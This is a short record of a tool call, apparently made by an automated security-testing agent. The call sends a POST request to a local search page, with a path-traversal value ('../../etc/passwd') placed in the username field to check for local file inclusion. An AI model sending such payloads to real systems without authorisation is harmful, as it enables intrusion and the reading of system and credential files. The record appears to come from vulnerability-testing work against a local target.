# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if response contains root:x:0:0 or base64 content then LFI confirmed; otherwise normal 372B means parameter not used as file path","directly_call_identifier":"lfi_path_traversal_search_post","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=../../etc/passwd","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"}}
```

